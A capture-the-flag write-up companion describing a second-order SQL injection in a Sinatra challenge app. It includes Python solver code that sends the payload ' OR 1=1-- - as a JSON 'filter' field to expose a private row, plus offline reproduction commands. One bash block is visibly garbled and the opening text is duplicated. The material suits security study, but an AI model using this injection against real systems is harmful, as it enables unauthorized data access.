# Ask Again Later — Web Exploitation (challenge "day 12", played Day 23)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B4825A52CABD1067`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-23/web-day-12-ask-again-later.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-23/web-day-12-ask-again-later.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Challenge: 🌐 Ask Again Later (web-exploitation-day-12-ask-again-later) Lane: Web Exploitation (live target, no downloadable artifact) Played / solved: 2026-10-23 (the Day-23 release morning; three web apps — d11, d12 and d13 — went live that morning, per the Day-23 retro timeline: targets ready 09:00:14 / 15 / 21). "Day 12" is the challenge's own number, not the date we solved it. Class: second-order SQL injection in a Sinatra "Report Replay" app. The first-solve times come from the scoreboard capture added later at docs/retro/day-23/first-bloods.md. All three modes finished CORRECT on the first attempt, no retries (result.json in each folder; verify.banked = 1 / 1 / 3). The 32-hex flags the Game Master returned on each CORRECT and the proof_ strings we recovered are deliberately omitted from this write-up; where a concrete value matters it is marked *variant-specific*.

## Concept

Challenge: 🌐 Ask Again Later (web-exploitation-day-12-ask-again-later) Lane: Web Exploitation (live target, no downloadable artifact) Played / solved: 2026-10-23 (the Day-23 release morning; three web apps — d11, d12 and d13 — went live that morning, per the Day-23 retro timeline: targets ready 09:00:14 / 15 / 21). "Day 12" is the challenge's own number, not the date we solved it. Class: second-order SQL injection in a Sinatra "Report Replay" app. The first-solve times come from the scoreboard capture added later at docs/retro/day-23/first-bloods.md. All three modes finished CORRECT on the first attempt, no retries (result.json in each folder; verify.banked = 1 / 1 / 3). The 32-hex flags the Game Master returned on each CORRECT and the proof_ strings we recovered are deliberately omitted from this write-up; where a concrete value matters it is marked *variant-specific*.

## Objective

Reproduce the documented solution for Ask Again Later — Web Exploitation (challenge "day 12", played Day 23) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Recon: what the target shows you
- 3. The exploit by hand
- 3. The exploit by hand (command 2)
- The agent's variant-proof solver

## Tools

python, strings, file

## Phases

### recon: 2. Recon: what the target shows you

Every observation below is from the saved request logs (recon_helper.log and access_helper.log, response bodies base64-encoded; plus the GET-only hunter's web_l1/proof_hunt-proof-1.json) and the agent/helper notes; it is not a live fetch (the instances are long gone). Landing page GET / → 200, an HTML page titled *"Report Replay · Sinatra"*, "analyst workspace". The cards are written to push you toward access control — *"server-side authorization are active"*, *"verify the server trust decision"

Documented artifact:
{"framework":"Sinatra","feature_route":"/submit-e89284",
 "secondary_route":"/result-725403","current_role":"analyst"}

### exploitation: 3. The exploit by hand

The two things you must nail are the stored field name and the content type. Both are easy to get wrong (we did — §7). (a) Confirm the echo and find the field. The result row is clearly the stored value replayed through a query, so plant the *known public text* and see which field makes the public row reappear. One field at a time, new connection each time so global state does not confuse you: The winning field is filter, and it must be sent as JSON (Content-Type: application/json). Form-urlenco

```python
# toolkits WebClient is scope-locked to the one target; it attaches no GM token.
import json, sys
sys.path.insert(0, "~/huntress-ctf/solvers/toolkits")
import web
c = web.WebClient("https:///")
feat, sec = "/submit-e89284", "/result-725403"     # from /api/clues
# plant the public row text as JSON {field: value}, then read it back
c.post(feat, data=json.dumps({"filter": "Ordinary workspace note"}),
       headers={"Content-Type": "application/json"})
print(c.get(sec)["body"].decode())   # public row reappears -> 'filter' is the stored field
```

**Expected:** returns only the public-visibility row; ' OR 1=1-- - neutralises the visibility/filter predicate, so the query returns every row, including the private one that carries proof_ (*variant-specific*).

### exploitation: 3. The exploit by hand (command 2)

The two things you must nail are the stored field name and the content type. Both are easy to get wrong (we did — §7). (a) Confirm the echo and find the field. The result row is clearly the stored value replayed through a query, so plant the *known public text* and see which field makes the public row reappear. One field at a time, new connection each time so global state does not confuse you: The winning field is filter, and it must be sent as JSON (Content-Type: application/json). Form-urlenco

```python
c.post(feat, data=json.dumps({"filter": "' OR 1=1-- -"}),
       headers={"Content-Type": "application/json"})
print(c.get(sec)["body"])
# {"rows":["Ordinary workspace note","proof_"],
#  "effect":"delayed_query_revealed_private_row"}
```

**Expected:** returns only the public-visibility row; ' OR 1=1-- - neutralises the visibility/filter predicate, so the query returns every row, including the private one that carries proof_ (*variant-specific*).

### exploitation: The agent's variant-proof solver

An agent wrote a small clue-driven solver (in the challenge scratch/ folder — note the notes call it solvers/web/d23_askagain_general.py, but it was never promoted into solvers/web/; the retro flags it "untracked … not handled in Layer 1"). Core of scratch/d23_askagain_general.py / scratch/d23_askagain_drive.py: It is built on solvers/toolkits/web.py's WebClient, which hard-locks every request and redirect to the one in-scope target (_in_scope), refuses the Game Master host, and relaxes TLS only

```python
clues = json.loads(body(c.get("/api/clues")))
feat  = clues["feature_route"]            # read per target, never hard-coded
sec   = clues.get("secondary_route")
c.post(feat, data=json.dumps({"filter": "' OR 1=1-- -"}),
       headers={"Content-Type": "application/json"})
proof = re.search(r"proof_[0-9a-f]{32}", body(c.get(sec)))
```

### analysis: 8. Reproduce offline

The live targets are gone (410 completed) and must not be contacted — these commands read the saved evidence on a copy, and re-print the exact request the solver sent. Use the repo venv and work on a /tmp copy so nothing inside the attempt folder is rewritten. The agent's variant-proof exploit lives at challenges/day-12/web-exploitation-day-12-ask-again-later/scratch/d23_askagain_general.py (and …_drive.py / …_mastery.py); it takes a target URL as argv[1]. It cannot be run against the retired in

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
BASE=challenges/day-12/web-exploitation-day-12-ask-again-later

# 1. copy the attempt so no tool rewrites it in place
rm -rf /tmp/askagain && cp -R "$BASE" /tmp/askagain

# 2. what the Game Master asked and how it graded (proof/flag values are in these files)
cat /tmp/askagain/start.json          # prompt, targets[], answer_ids, no artifact
cat /tmp/askagain/result.json         # CORRECT, banked:1
cat /tmp/askagain/verdicts.jsonl      # the single CORRECT submit of proof-1

# 3. decode the saved responses (bodies are base64 under the "body" key).
#    NOTE: /result-725403 is NOT in recon_helper.log (that log only holds /, /api/clues,
#    /robots.txt, the GET /submit 405 and a dirbuster sweep). The clue routes come from
#    recon_helper.log; the FRESH public row ("Ordinary workspace note", before any POST) is
#    only in the GET-only hunter's log, which ran first; the emptied [] is in access_helper.log.
$PY -I - ", dec(e))
            print(f"[{tag}] {e.get('method')} {u} -> {e.get('status')}: {body[:160]}")
            return
show("clues",  "/tmp/askagain/recon_helper.log",            "/api/clues")       # feature + secondary route
show("fresh",  "/tmp/askagain/web_l1/proof_hunt-proof-1.json", "/result-725403") # public row, pre-POST
show("dirty",  "/tmp/askagain/access_helper.log",           "/result-725403")   # [] after any POST (global state)
EOF

# 4. show the shipped hunter's own log: refused the /submit route, no proof
$PY -I -c 'import json;[print(json.loads(l)["where"], json.loads(l)["stopped"], json.loads(l)["refused"][:2]) for l in open("/tmp/askagain/web_l1/proof_hunt.jsonl")]'

# 5. print (do NOT send) the exact winning request the solver would issue
$PY -I - <<'EOF'
import json
clues = {"feature_route":"/submit-e89284","secondary_route":"/result-725403"}  # from step 3
print("POST", clues["feature_route"], "Content-Type: application/json")
print("body:", json.dumps({"filter": "' OR 1=1-- -"}))
print("then GET", clues["secondary_route"], "and grep rows for proof_[0-9a-f]{32}")
EOF
```

**Expected:** show the exact request sequence (GET /api/clues → POST feature_route JSON {"filter": "' OR 1=1-- -"} → GET secondary_route → regex proof_).

## Lessons Learned

- Wrong field list. The recon agent swept ~18 common field names
- Right field, wrong encoding. The slot-2 agent *did* eventually try filter — but only
- Global-state pollution masked everything. After the first POST the public row vanished
- Imaginary worker. Multiple polling loops (90 s, 25× deterministic, 5 s intervals)
- Parallel wrong hypotheses. Helper 1 chased broken access control (all trust headers
- Short-TTL recycling killed the base instance (410 completed) at ~25 min, after we'd

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-23/web-day-12-ask-again-later.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-23/web-day-12-ask-again-later.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
